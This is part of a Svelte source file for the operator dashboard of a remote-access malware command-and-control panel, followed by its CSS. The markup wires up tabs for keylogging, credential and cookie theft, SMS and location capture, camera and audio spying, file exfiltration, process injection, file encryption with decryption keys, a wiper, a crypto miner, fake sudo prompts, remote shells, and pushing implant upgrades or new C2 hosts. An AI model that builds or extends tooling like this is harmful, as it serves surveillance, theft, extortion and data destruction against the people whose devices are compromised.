              <button class="del-btn-sm queue-del" on:click={() => removeQueueItem(i)} title="Remove">✕</button>
            </div>
          {/each}
        </div>
      {/if}
      <div class="queue-add-row">
        <input class="queue-input" type="text" bind:value={queueAddCmd}
          placeholder="command (e.g. screenshot, keylogger, recon)"
          on:keydown={e => e.key === 'Enter' && addQueueItem()} />
        <input class="queue-input queue-arg-input" type="text" bind:value={queueAddArg}
          placeholder="arg (optional)"
          on:keydown={e => e.key === 'Enter' && addQueueItem()} />
        <button class="tbtn" on:click={addQueueItem} disabled={!queueAddCmd.trim() || queueLoading}>
          {queueLoading ? '…' : 'Add'}
        </button>
      </div>
    </div>
    {/if}

    {#if patchExpanded}
    <div class="patch-panel">
      <div class="patch-grid">
        <div class="patch-field">
          <span class="patch-label">SLEEP (ms)</span>
          <input type="number" class="patch-input" bind:value={patchSleep} placeholder="e.g. 5000" min="100" max="86400000" />
        </div>
        <div class="patch-field">
          <span class="patch-label">JITTER (%)</span>
          <input type="number" class="patch-input" bind:value={patchJitter} placeholder="e.g. 20" min="0" max="90" />
        </div>
        <div class="patch-field">
          <span class="patch-label">C2 HOST</span>
          <input type="text" class="patch-input" bind:value={patchHost} placeholder="new.c2.host" spellcheck="false" />
        </div>
        <div class="patch-field">
          <span class="patch-label">C2 PORT</span>
          <input type="number" class="patch-input" bind:value={patchPort} placeholder="e.g. 443" min="1" max="65535" />
        </div>
      </div>
      <div class="patch-actions">
        <button class="tbtn" disabled={patchSending || lockedByOther || (!patchSleep && patchJitter === '' && !patchHost && !patchPort)}
          on:click={sendPatch}>
          {patchSending ? 'Sending...' : 'Apply Patch'}
        </button>
        {#if patchStatus}
          <span class="patch-status" class:ok={patchStatus.ok} class:err={!patchStatus.ok}>
            {patchStatus.msg}
          </span>
        {/if}
      </div>
    </div>
    {/if}

    {#if upgradeExpanded}
    <div class="patch-panel">
      <div class="upgrade-row">
        <span class="patch-label">BUILD</span>
        <select class="patch-input upgrade-select" bind:value={upgradeSelectedBuild}>
          <option value="">Select a build...</option>
          {#each upgradeBuilds as b}
            {@const _uname = b.name === 'implant' ? `implant·${b.build_id.slice(-6)}` : b.name}
            <option value={b.build_id}>{_uname} — {b.target_os}/{b.target_arch} [{formatBytes(b.binary_size || 0)}] ({fmtTs(b.built_at)})</option>
          {/each}
        </select>
        <button class="tbtn" disabled={upgradeSending || !upgradeSelectedBuild || lockedByOther}
          on:click={sendUpgrade}>
          {upgradeSending ? 'Pushing...' : 'Push Upgrade'}
        </button>
        {#if upgradeStatus}
          <span class="patch-status" class:ok={upgradeStatus.ok} class:err={!upgradeStatus.ok}>
            {upgradeStatus.msg}
          </span>
        {/if}
      </div>
    </div>
    {/if}

    {#if lockedByOther}
    <div class="locked-banner">
      Locked by {lockOwnerName} — read-only
    </div>
    {/if}
    {/if}

    <div class="c2-content">

      {#if c2SubTab === 'OVERVIEW'}
      <C2Overview {audioFiles} bind:c2SubTab {cookieFiles} {credFiles} {currentPlatform} {fileExfilFiles} {isSelectedOnline} {keylogFiles} {lockedByOther} {procList} {queueItems} {reconFiles} {requestShell} {screenshotFiles} {selCaps} {selectedSession} {selectedSid} {triggerCmd}  />
      {/if}

      {#if c2SubTab === 'FEED'}
      <C2Feed {isSelectedOnline} {selectedSid}  />
      {/if}

      {#if c2SubTab === 'SCREENSHOTS'}
      <C2Screenshots bind:androidStreamFps bind:androidStreamQuality {autoRefreshScreenshots} {currentPlatform} {deleteFile} {lockedByOther} {screenshotFiles} bind:screenshotInterval bind:screenshotMode {selectedSid} {toggleAutoRefresh} {triggerCmd} {triggerFeedback} bind:webcamInterval bind:webcamMode  />
      {/if}

      {#if c2SubTab === 'KEYLOG'}
      <C2Keylog {currentPlatform} {keylogFiles} {keylogLoading} {keylogMerged} {lockedByOther} {selectedSid} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'CLIPBOARD'}
      <C2Clipboard {clipboardFiles} {downloadExfilFile} {expandedFiles} {fileContents} {lockedByOther} {selectedSid} {toggleFileExpand} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'RECON'}
      <C2Recon {currentPlatform} {expandedFiles} {fileContents} {lockedByOther} {reconFiles} {selectedSid} {toggleFileExpand} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'AUDIO'}
      <C2Audio bind:androidAmbientDur bind:audioDuration {audioFiles} bind:audioMode {currentPlatform} {deleteFile} {downloadExfilFile} {lockedByOther} {selectedSid} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'CREDS'}
      <C2Creds {cookieFiles} {credFiles} {currentPlatform} {downloadExfilFile} {expandedFiles} {fileContents} {lockedByOther} {selCaps} {selectedSid} {toggleFileExpand} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'SMS'}
      <C2Sms {currentPlatform} {expandedFiles} {fileContents} {lockedByOther} {selectedSid} {smsFiles} {toggleFileExpand} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'LOCATION'}
      <C2Location {expandedFiles} {fileContents} {locationFiles} {lockedByOther} {selectedSid} {toggleFileExpand} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'FILES'}
      <C2Files {deleteFile} {downloadExfilFile} bind:filesTagFilter {filteredAllFiles}  />
      {/if}

      {#if c2SubTab === 'EXFIL'}
      <C2Exfil bind:androidMediaDocId bind:androidMediaLimit bind:androidMediaPhotoId bind:androidMediaVideoId {currentPlatform} {deleteFile} {downloadExfilFile} {exfilByPath} bind:exfilContents bind:exfilExpanded bind:exfilPathInput {fileExfilFiles} {lockedByOther} {selectedSid} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'ARCHIVES'}
      <C2Archives {archivesLoaded} {archivingNow} {downloadArchive} {exfilArchives} {loadArchives} {triggerArchiveNow}  />
      {/if}

      {#if c2SubTab === 'CAMERA'}
      <C2Camera bind:androidCamSide {deleteFile} {lockedByOther} {screenshotFiles} {selectedSid} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'ACCOUNTS'}
      <C2Accounts {allFiles} {downloadExfilFile} {expandedFiles} {fileContents} {lockedByOther} {selectedSid} {toggleFileExpand} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'APPS'}
      <C2Apps {allFiles} bind:androidAppCheckPkgs bind:androidInstallUrl bind:androidLaunchPkg bind:androidOpenUrl {expandedFiles} {fileContents} {lockedByOther} {selectedSid} {toggleFileExpand} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'MSG'}
      <C2Msg {allFiles} bind:androidMsgTarget bind:androidSimMsg bind:androidSimSubId bind:androidSimTo {expandedFiles} {fileContents} {lockedByOther} {selectedSid} {toggleFileExpand} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'A11Y'}
      <C2A11y {allFiles} bind:androidA11yNodeId bind:androidA11yScrollDir bind:androidA11ySwDur bind:androidA11ySwX1 bind:androidA11ySwX2 bind:androidA11ySwY1 bind:androidA11ySwY2 bind:androidA11yTapX bind:androidA11yTapY bind:androidA11yText bind:androidA11yTextId {expandedFiles} {fileContents} {lockedByOther} {selectedSid} {toggleFileExpand} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'DORMANT'}
      <C2Dormant bind:androidDormantUntil {lockedByOther} {selectedSid} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'PAYLOAD'}
      <C2Payload {deletePayload} {lockedByOther} {payloadFiles} {payloadUploadMsg} {payloadUploading} bind:selectedPayload {selectedSid} {triggerCmd} {triggerFeedback} {uploadPayload}  />
      {/if}

      {#if c2SubTab === 'LOAD'}
      <C2Load {currentPlatform} {executeLoad} {handleLoadFile} bind:loadArgs {loadFile} {loadRunning} {loadStatus} bind:loadType {loaderAcceptMap} {lockedByOther} {selectedSid}  />
      {/if}

      {#if c2SubTab === 'REMOTE'}
      <C2Remote {currentPlatform} bind:isDragging {lockedByOther} {rdActive} bind:rdCanvas {rdFps} {rdHasFrame} {rdKeyDown} {rdKeyUp} {rdMouseDown} {rdMouseMove} {rdMouseUp} {rdRefresh} {rdScreenH} {rdScreenW} {rdScroll} {rdStart} {rdStop} bind:rdViewerEl {rdWs} {selectedSid} {triggerCmd} {triggerFeedback}  />
      {/if}


      {#if c2SubTab === 'TOAST'}
      <C2Toast {TOAST_AUMIDS} {TOAST_SCENARIOS} {applyToastScenario} {lockedByOther} {selectedSid} {sendToast} bind:toastAumidKey bind:toastBody bind:toastBtnText bind:toastBtnUrl bind:toastCustomAumid {toastSending} {toastStatus} bind:toastTitle  />
      {/if}

      {#if c2SubTab === 'DEBUG'}
      <C2Debug bind:androidModClass bind:androidModExecName bind:androidModInvokeArg bind:androidModInvokeMethod bind:androidModInvokeName bind:androidModKey bind:androidModName bind:androidModNamedClass bind:androidModNamedUrl bind:androidModUnloadName bind:androidModUrl bind:androidNotifDismissPkg bind:androidNotifSuppressPkg bind:androidNotifSuppressRegex bind:androidOverlayContent bind:androidOverlayH bind:androidOverlayId bind:androidOverlayW bind:androidOverlayX bind:androidOverlayY bind:androidPermName bind:androidSettingsAction {currentPlatform} {debugFiles} {expandedFiles} {fileContents} {lockedByOther} {selectedSid} {toggleFileExpand} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'DESTRUCT'}
      <C2Destruct {copyKey} {currentPlatform} {downloadDecryptScript} {encryptKeys} {encryptKeysLoading} {encryptLastKey} bind:encryptPath {encryptSending} {loadEncryptKeys} {lockedByOther} {selectedSid} {sendEncrypt} {sendWiper} {triggerCmd} {triggerFeedback} bind:wiperConfirm {wiperSending}  />
      {/if}


      {#if c2SubTab === 'PROCESSES'}
      <C2Processes {currentPlatform} bind:expandedPid {injectProc} {killProc} {lockedByOther} {procActionLog} {procAutoRefresh} bind:procFilter bind:procInjectPid bind:procInjectTech {procLastTs} {procList} {procLoading} {procSortCol} {procSortDir} bind:procTableWrap bind:procUserFilter {refreshProcList} {resumeProc} {selCaps} {selectedSid} {sessionModules} {setPriority} {sortProc} {suspendProc} {toggleProcAutoRefresh} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'FILESBROWSER'}
      <C2Filesbrowser {browseFs} {currentPlatform} {deleteAllSessionExfil} {deleteExfilFile} {deleteSessionRecord} {downloadExfilFile} {fsBrowseUp} {fsDeleteEntry} {fsEntries} {fsGetFile} {fsHistory} {fsLoading} {fsPath} bind:fsPathInput bind:fsPushDest bind:fsPushFile {fsPushResults} {fsPushing} {fsReadResults} {lockedByOther} {pushFile} {selectedSid} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'LINTOOLS'}
      <C2Lintools bind:linAfTimestompRef bind:linAfTimestompTarget bind:linAfUser bind:linFakeSudoPolkitText {lockedByOther} {selCaps} {selectedSid} {triggerCmd} {triggerFeedback}  />
      {/if}

      {#if c2SubTab === 'MINER'}
      <C2Miner {_minerPolling} {isSelectedOnline} {lockedByOther} {minerStart} {minerStat} {minerStatus} {minerStop} {selectedSid}  />
      {/if}

      {#if c2SubTab === 'SHELL'}
      <C2Shell {disconnectShell} {isSelectedOnline} {lockedByOther} {requestShell} {selectedSid} {setShell} bind:shellInput {shellKeydown} {shellOutput} bind:shellOutputEl {wsShell}  />
      {/if}


    </div>
  </div>
</div>

<style>
  .toast-wrap {
    padding: 1rem;
    display: flex;
    flex-direction: column;
    gap: 0;
    max-width: 560px;
  }
  .toast-row {
    display: flex;
    align-items: center;
    gap: 0.6rem;
    margin-bottom: 0.4rem;
  }
  .toast-row-top { align-items: flex-start }
  .toast-label {
    font-family: var(--mono);
    font-size: 0.62rem;
    font-weight: 700;
    letter-spacing: 0.1em;
    color: var(--text-3);
    text-transform: uppercase;
    width: 88px;
    flex-shrink: 0;
  }
  .toast-scenarios {
    display: flex;
    flex-wrap: wrap;
    gap: 0.3rem;
  }
  .toast-body { resize: vertical; line-height: 1.45 }
  .toast-note {
    font-family: var(--mono);
    font-size: 0.65rem;
    color: var(--text-3);
    line-height: 1.5;
    margin-top: 0.2rem;
    margin-bottom: 0.2rem;
  }
  .toast-note code { color: var(--text-2) }
  .toast-status {
    margin-top: 0.5rem;
    padding: 0.35rem 0.7rem;
    border-radius: 5px;
    font-family: var(--mono);
    font-size: 0.75rem;
    animation: fade-up 0.15s ease;
  }
  .toast-status.ok  { background: rgba(61,153,112,0.08);  color: var(--green); border: 1px solid rgba(61,153,112,0.25) }
  .toast-status.err { background: rgba(192,64,64,0.08);   color: var(--red);   border: 1px solid rgba(192,64,64,0.25) }

  .c2-layout { display: flex; flex: 1; overflow: hidden }

  .sessions-sidebar {
    width: 260px;
    min-width: 180px;
    max-width: 460px;
    display: flex;
    flex-direction: column;
    flex-shrink: 0;
    overflow: hidden;
    background: var(--bg-2);
  }

  .c2-drag-handle {
    width: 5px;
    background: var(--border);
    cursor: col-resize;
    flex-shrink: 0;
    position: relative;
    transition: background 0.15s;
  }
  .c2-drag-handle::after { content: ''; position: absolute; inset: 0 -4px; }
  .c2-drag-handle:hover, .c2-drag-handle.dragging { background: var(--accent); }

  .panel-head {
    display: flex;
    align-items: center;
    justify-content: space-between;
    padding: 0.55rem 0.85rem;
    border-bottom: 1px solid var(--border);
    flex-shrink: 0;
  }
  .panel-title {
    font-family: var(--mono);
    font-size: 0.65rem;
    font-weight: 700;
    letter-spacing: 0.14em;
    color: var(--text);
  }

  .session-list {
    overflow-y: auto;
    flex-shrink: 0;
    max-height: 260px;
  }

  .session-item {
    padding: 0.5rem 0.7rem;
    cursor: pointer;
    border-bottom: 1px solid var(--border);
    transition: background 0.12s, border-left-color 0.15s;
    border-left: 2px solid transparent;
    animation: slide-in 0.25s ease;
  }
  .session-item:hover { background: var(--bg-3) }
  .session-item.selected {
    background: #141414;
    border-left-color: var(--text);
  }

  .sess-top {
    display: flex;
    align-items: center;
    gap: 6px;
    margin-bottom: 3px;
  }
  .sess-dot {
    width: 6px;
    height: 6px;
    border-radius: 50%;
    background: var(--green);
    flex-shrink: 0;
  }
  .sess-dot-online { background: var(--green); }
  .sess-dot-offline { background: var(--text-3); opacity: 0.5; }
  .sess-offline { opacity: 0.65; }
  .sess-dismiss {
    margin-left: auto;
    background: none;
    border: none;
    color: var(--text-3);
    cursor: pointer;
    font-size: 0.85rem;
    line-height: 1;
    padding: 0 2px;
    opacity: 0;
    transition: opacity 0.12s, color 0.12s;
  }
  .session-item:hover .sess-dismiss { opacity: 1; }
  .sess-dismiss:hover { color: var(--red); }
  .clear-inactive-btn {
    background: none;
    border: 1px solid rgba(192,64,64,0.35);
    border-radius: 3px;
    color: var(--text-3);
    cursor: pointer;
    font-family: var(--mono);
    font-size: 0.6rem;
    letter-spacing: 0.04em;
    padding: 1px 5px;
    margin-left: auto;
  }
  .clear-inactive-btn:hover { color: var(--red); border-color: var(--red); }
  .sess-status-badge {
    font-family: var(--mono);
    font-size: 0.55rem;
    letter-spacing: 0.06em;
    color: var(--text-3);
    border: 1px solid var(--border);
    border-radius: 3px;
    padding: 1px 4px;
    flex-shrink: 0;
  }
  .offline-banner {
    background: rgba(255,100,100,0.06);
    border-bottom: 1px solid rgba(255,100,100,0.2);
    color: var(--text-2);
    font-family: var(--mono);
    font-size: 0.7rem;
    padding: 6px 1rem;
    letter-spacing: 0.04em;
  }
  .offline-msg {
    padding: 2rem 1.5rem;
    color: var(--text-3);
    font-family: var(--mono);
    font-size: 0.72rem;
    text-align: center;
  }
  .sess-label {
    font-family: var(--mono);
    font-size: 0.72rem;
    font-weight: 600;
    color: var(--text);
    flex: 1;
    min-width: 0;
    overflow: hidden;
    text-overflow: ellipsis;
    white-space: nowrap;
  }
  .sess-via {
    font-family: var(--mono);
    font-size: 0.58rem;
    font-weight: 700;
    letter-spacing: 0.08em;
    padding: 1px 4px;
    border-radius: 3px;
    flex-shrink: 0;
  }
  .via-shell { background: rgba(255,255,255,0.06); color: var(--text-3) }
  .via-unknown { background: rgba(255,255,255,0.04); color: var(--text-3); opacity: .8 }
  .via-android { background: rgba(100,220,100,0.10); color: #6dc96d }
  .via-linux { background: rgba(250,180,60,0.10); color: #c8a040 }
  .via-macos { background: rgba(160,190,220,0.13); color: #8eb4d4 }
  .spoke-badge {
    font-size: 0.55rem; padding: 1px 5px; border-radius: 3px;
    background: rgba(99,102,241,0.18); color: #818cf8;
    border: 1px solid rgba(99,102,241,0.35);
    font-family: var(--mono); max-width: 80px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap;
  }
  .p2p-badge {
    font-size: 0.55rem; padding: 1px 5px; border-radius: 3px;
    background: rgba(34,197,94,0.12); color: #4ade80;
    border: 1px solid rgba(34,197,94,0.30);
    font-family: var(--mono); white-space: nowrap;
  }
  .sess-bottom { display: flex; justify-content: space-between }
  .sess-addr {
    font-family: var(--mono);
    font-size: 0.62rem;
    color: var(--text-3);
  }
  .sess-age {
    font-family: var(--mono);
    font-size: 0.6rem;
    color: var(--text-3);
    opacity: 0.6;
  }

  .qcmd-title {
    font-family: var(--mono);
    font-size: 0.58rem;
    font-weight: 700;
    letter-spacing: 0.14em;
    color: var(--text-3);
    margin-bottom: 4px;
    padding-bottom: 3px;
    border-bottom: 1px solid var(--border);
  }
  .sess-filter {
    padding: 0.5rem 0.6rem;
    border-top: 1px solid var(--border);
    overflow-y: auto;
    display: flex;
    flex-direction: column;
    gap: 2px;
    flex: 1;
  }
  .filter-sess-btn {
    padding: 3px 7px;
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
    font-family: var(--mono);
    font-size: 0.65rem;
    cursor: pointer;
    border-radius: 4px;
    text-align: left;
    display: flex;
    align-items: center;
    gap: 4px;
    transition: all 0.1s;
  }
  .filter-sess-btn:hover { background: var(--bg-3) }
  .filter-sess-btn.active {
    border-color: var(--text-3);
    color: var(--text);
    background: rgba(255,255,255,0.04);
  }

  .c2-main { flex: 1; display: flex; flex-direction: column; overflow: hidden }

  .subtab-bar {
    display: flex;
    border-bottom: 1px solid var(--border);
    flex-shrink: 0;
    background: var(--bg-2);
    overflow-x: auto;
  }
  .stab {
    padding: 0.5rem 0.9rem;
    font-family: -apple-system, 'Segoe UI', system-ui, sans-serif;
    font-size: 13px;
    font-weight: 500;
    background: transparent;
    border: none;
    border-bottom: 2px solid transparent;
    color: var(--text-3);
    cursor: pointer;
    transition: color 0.12s, border-color 0.12s;
    white-space: nowrap;
  }
  .stab:hover { color: var(--text-2) }
  .stab.active { color: var(--text); border-bottom-color: var(--accent) }
  .stab.cap-missing { color: var(--text-4, #555); opacity: 0.6 }
  .stab.cap-missing:hover { color: var(--text-3); opacity: 0.8 }
  .stab.cap-missing.active { color: var(--text-3); border-bottom-color: #555; opacity: 0.8 }
  .cap-warn-badge {
    display: inline-flex;
    align-items: center;
    justify-content: center;
    width: 13px;
    height: 13px;
    border-radius: 50%;
    background: #c0392b;
    color: #fff;
    font-size: 9px;
    font-weight: 700;
    line-height: 1;
    margin-left: 4px;
    vertical-align: middle;
  }

  .c2-content { flex: 1; overflow: hidden; display: flex; flex-direction: column }

  .toolbar {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    padding: 0.5rem 0.75rem;
    border-bottom: 1px solid var(--border);
    flex-shrink: 0;
    flex-wrap: wrap;
    background: var(--bg-2);
  }
  .toolbar-sep {
    width: 1px;
    height: 18px;
    background: var(--border);
    margin: 0 0.2rem;
  }

  .feed { flex: 1; overflow-y: auto }
  .feed-row {
    display: flex;
    align-items: center;
    gap: 8px;
    padding: 5px 10px;
    border-bottom: 1px solid #1e1e1e;
    flex-wrap: wrap;
    animation: fade-up 0.15s ease;
  }
  .feed-row:hover { background: var(--bg-2) }
  .feed-ts   { font-family:var(--mono); font-size:0.65rem; color:var(--text-3); white-space:nowrap }
  .feed-tag  { font-family:var(--mono); font-size:0.62rem; font-weight:700; padding:2px 6px; border-radius:3px; border:1px solid; white-space:nowrap }
  .feed-sess { font-family:var(--mono); font-size:0.62rem; color:var(--text-3); max-width:120px; overflow:hidden; text-overflow:ellipsis; white-space:nowrap }
  .feed-file { font-family:var(--mono); font-size:0.72rem; color:var(--text-2); flex:1 }
  .feed-size { font-family:var(--mono); font-size:0.62rem; color:var(--text-3); white-space:nowrap }
  .feed-thumb {
    height: 32px;
    width: auto;
    cursor: pointer;
    border-radius: 3px;
    border: 1px solid var(--border);
    transition: transform 0.15s, border-color 0.15s;
  }
  .feed-thumb:hover { transform: scale(1.08); border-color: var(--text-3) }

  .gallery-wrap { flex: 1; overflow-y: auto; display: flex; flex-direction: column }
  .gallery-grid {
    display: grid;
    grid-template-columns: repeat(auto-fill, minmax(220px, 1fr));
    gap: 8px;
    padding: 0.75rem;
  }
  .gallery-card {
    background: var(--bg-2);
    border: 1px solid var(--border);
    border-radius: 8px;
    overflow: hidden;
    cursor: pointer;
    transition: border-color 0.15s;
  }
  .gallery-card:hover {
    border-color: var(--text-3);
  }
  .gallery-card img { width:100%; height:110px; object-fit:cover; display:block }
  .gallery-info { padding: 5px 8px; display:flex; align-items:center; gap:6px; font-family:var(--mono); font-size:0.62rem; color:var(--text-3) }
  .gtag { font-weight:700 }

  .keylog-wrap { flex:1; overflow-y:auto; display:flex; flex-direction:column }
  .kl-viewer { flex:1; overflow-y:auto; padding:6px 0 }
  .kl-window {
    display: flex;
    align-items: center;
    gap: 10px;
    padding: 5px 14px;
    margin: 3px 0;
    background: rgba(255,255,255,0.02);
    border-left: 3px solid var(--text-3);
  }
  .kl-wtime { font-family:var(--mono); color:var(--text-3); font-size:0.68rem; white-space:nowrap }
  .kl-wtitle { font-family:var(--mono); color:var(--text); font-size:0.78rem; font-weight:600 }
  .kl-text { margin:0; padding:3px 14px; font-size:0.85rem; line-height:1.7; color:var(--text); font-family:var(--mono); white-space:pre-wrap; word-break:break-all }
  :global(.kl-key) {
    display: inline-block; padding: 1px 5px; margin: 0 1px;
    background: var(--bg-3); border: 1px solid var(--border);
    border-radius: 3px; font-size: 0.65rem; color: var(--text-2); vertical-align: baseline;
  }
  :global(.kl-ret) { color: #4a7a6a }
  :global(.kl-bs)  { color: #a06060 }
  :global(.kl-mod) { color: var(--text-2); background: var(--bg-3); border-color: var(--border) }
  :global(.kl-media) { color: var(--text) }
  :global(.kl-hex) { color: #806040; font-size: 0.58rem }

  .text-file-wrap, .audio-wrap, .exfil-wrap, .payload-wrap, .load-wrap, .files-wrap, .remote-wrap {
    flex: 1; overflow-y: auto; display: flex; flex-direction: column
  }
  .tfile-item { border-bottom: 1px solid #1e1e1e }
  .tfile-head {
    display: flex;
    align-items: center;
    gap: 8px;
    padding: 0.45rem 0.75rem;
    background: var(--bg-2);
  }
  .tfile-head.clickable { cursor: pointer }
  .tfile-head.clickable:hover { background: var(--bg-3) }
  .toggle-icon { font-family:var(--mono); color:var(--text-3); font-size:0.7rem; flex-shrink:0 }
  .tfile-name { font-family:var(--mono); font-size:0.72rem; color:var(--text-2); flex:1 }
  .tfile-meta { font-family:var(--mono); font-size:0.62rem; color:var(--text-3) }
  .tfile-body {
    padding: 0.7rem 0.9rem;
    font-family:var(--mono);
    font-size: 0.72rem;
    color: #6a9060;
    background: #020406;
    overflow-x: auto;
    max-height: 280px;
    overflow-y: auto;
    white-space: pre-wrap;
  }
  .recon-body { color: #34d399 }
  .clipboard-img { max-width: 100%; cursor: pointer; display: block }

  .audio-mode-sel {
    padding: 0.25rem 0.5rem;
    background: var(--bg-3);
    border: 1px solid var(--border);
    color: var(--text-2);
    font-family: var(--mono);
    font-size: 0.72rem;
    border-radius: 4px;
    cursor: pointer;
  }
  .audio-dur-lbl {
    display: flex;
    align-items: center;
    gap: 4px;
  }
  .audio-dur-input {
    width: 52px;
    padding: 0.25rem 0.4rem;
    background: var(--bg-3);
    border: 1px solid var(--border);
    color: var(--text);
    font-family: var(--mono);
    font-size: 0.72rem;
    border-radius: 4px;
    text-align: center;
  }
  .audio-dur-input::-webkit-inner-spin-button { opacity: 0.5 }
  .audio-stop-btn:not(:disabled) {
    border-color: rgba(239, 68, 68, 0.4);
    color: var(--red, #ef4444);
  }
  .audio-stop-btn:hover:not(:disabled) {
    border-color: rgba(239, 68, 68, 0.7) !important;
    color: #ef4444 !important;
    background: rgba(239, 68, 68, 0.08) !important;
  }

  .audio-item { padding: 0.5rem 0.75rem; border-bottom: 1px solid #1e1e1e }
  .audio-meta { display:flex; align-items:center; gap:8px; margin-bottom:5px }
  .audio-player { width:100%; height:30px; border-radius:4px }

  .tag-filter-btn {
    padding: 2px 7px;
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
    font-family: var(--mono);
    font-size: 0.62rem;
    cursor: pointer;
    border-radius: 4px;
    transition: all 0.1s;
  }
  .tag-filter-btn:hover { color: var(--text-2) }
  .tag-filter-btn.active {
    border-color: var(--text-3);
    color: var(--text);
    background: rgba(255,255,255,0.04);
  }
  .file-table { flex:1; overflow-y:auto }
  .file-row {
    display: flex;
    align-items: center;
    gap: 8px;
    padding: 5px 10px;
    border-bottom: 1px solid #1e1e1e;
  }
  .file-row:hover { background: var(--bg-2) }
  .file-tag-badge { font-family:var(--mono); font-size:0.62rem; font-weight:700; width:80px; flex-shrink:0 }
  .file-name { font-family:var(--mono); font-size:0.72rem; color:var(--text-2); flex:1; min-width:0; overflow:hidden; text-overflow:ellipsis; white-space:nowrap }
  .file-size { font-family:var(--mono); font-size:0.62rem; color:var(--text-3); width:60px; text-align:right; flex-shrink:0 }
  .file-ts   { font-family:var(--mono); font-size:0.62rem; color:var(--text-3); width:130px; text-align:right; flex-shrink:0 }

  .exfil-item { border-bottom: 1px solid #1e1e1e }
  .exfil-row { display:flex; align-items:center; gap:8px; padding:0.45rem 0.75rem }
  .exfil-row:hover { background: var(--bg-2) }
  .ext-badge {
    background: var(--bg-3);
    border: 1px solid var(--border);
    color: var(--text-3);
    font-family: var(--mono);
    font-size: 0.6rem;
    font-weight: 700;
    padding: 2px 5px;
    border-radius: 3px;
    letter-spacing: 0.08em;
    flex-shrink: 0;
    width: 36px;
    text-align: center;
  }
  .exfil-info { flex:1; min-width:0 }
  .exfil-name { display:block; font-family:var(--mono); font-size:0.72rem; color:var(--text-2) }
  .exfil-path { display:block; font-family:var(--mono); font-size:0.62rem; color:var(--text-3); overflow:hidden; text-overflow:ellipsis; white-space:nowrap }
  .exfil-size { font-family:var(--mono); font-size:0.62rem; color:var(--text-3); width:60px; text-align:right; flex-shrink:0 }
  .exfil-ts   { font-family:var(--mono); font-size:0.62rem; color:var(--text-3); width:130px; text-align:right; flex-shrink:0 }
  .exfil-btns { display:flex; gap:4px }

  .payload-hint {
    padding: 0.4rem 0.75rem;
    font-family: var(--mono);
    font-size: 0.68rem;
    color: var(--text-3);
    border-bottom: 1px solid #1e1e1e;
  }
  .upload-lbl { cursor: pointer }
  .upload-lbl.disabled { opacity: 0.4; cursor: not-allowed }

  .load-wrap { display: flex; flex-direction: column; height: 100% }
  .load-type-select {
    background: #1a1a1a; border: 1px solid #333; color: var(--text-1);
    padding: 0.3rem 0.5rem; font-family: var(--mono); font-size: 0.75rem;
    border-radius: 3px;
  }
  .load-args-input {
    background: #1a1a1a; border: 1px solid #333; color: var(--text-1);
    padding: 0.3rem 0.5rem; font-family: var(--mono); font-size: 0.75rem;
    border-radius: 3px; flex: 1; max-width: 300px;
  }
  .load-args-input::placeholder { color: var(--text-3) }
  .load-output-list { flex: 1; overflow-y: auto; padding: 0.5rem 0.75rem }
  .load-output-entry {
    display: flex; align-items: center; gap: 0.5rem;
    padding: 0.35rem 0; border-bottom: 1px solid #1e1e1e;
    font-size: 0.75rem; font-family: var(--mono);
  }

  .remote-cards {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(280px, 1fr));
    gap: 0.75rem;
    padding: 0.75rem;
    overflow-y: auto;
    flex: 1;
  }
  .remote-card {
    background: var(--bg-2);
    border: 1px solid var(--border);
    border-radius: 8px;
    padding: 0.8rem;
    display: flex;
    flex-direction: column;
    gap: 0.4rem;
  }
  .remote-card-title {
    font-family: var(--mono);
    font-size: 0.78rem;
    font-weight: 700;
    color: var(--text);
  }
  .remote-card-desc {
    font-size: 0.75rem;
    color: var(--text-3);
    line-height: 1.5;
  }
  .rd-viewer {
    flex: 1;
    display: flex;
    align-items: flex-start;
    justify-content: center;
    background: #000;
    border: 1px solid var(--border);
    border-radius: 6px;
    overflow: hidden;
    cursor: crosshair;
    outline: none;
    min-height: 300px;
    position: relative;
  }
  .rd-viewer:focus { border-color: var(--text-3) }
  .rd-frame {
    max-width: 100%;
    max-height: calc(100vh - 180px);
    object-fit: contain;
    user-select: none;
    pointer-events: none;
    image-rendering: auto;
  }
  .rd-waiting {
    position: absolute;
    top: 50%;
    left: 50%;
    transform: translate(-50%, -50%);
  }
  .rd-hint {
    font-family: var(--mono);
    font-size: 0.65rem;
    color: var(--text-3);
    margin-top: 0.3rem;
    text-align: center;
  }
  .remote-cmd {
    font-family: var(--mono);
    font-size: 0.65rem;
    color: var(--green);
    background: rgba(74,222,128,0.06);
    padding: 5px 8px;
    border-radius: 4px;
    border: 1px solid rgba(74,222,128,0.15);
    word-break: break-all;
    display: block;
    margin-top: 0.2rem;
  }

  /* ── PROCESSES / FILESBROWSER ── */
  .sysinfo-wrap { flex:1; display:flex; flex-direction:column; overflow:hidden }
  .si-filter { flex:1; max-width:260px }
  .sort-hdr { cursor:pointer; user-select:none }
  .sort-hdr:hover { color:var(--c-accent) }
  .proc-row { cursor:pointer }
  .proc-row-expanded td { background:var(--bg-2) }
  .proc-actions { white-space:nowrap; padding:0.15rem 0.4rem }
  .proc-act-btn {
    background:transparent; border:1px solid var(--border); color:var(--text-2);
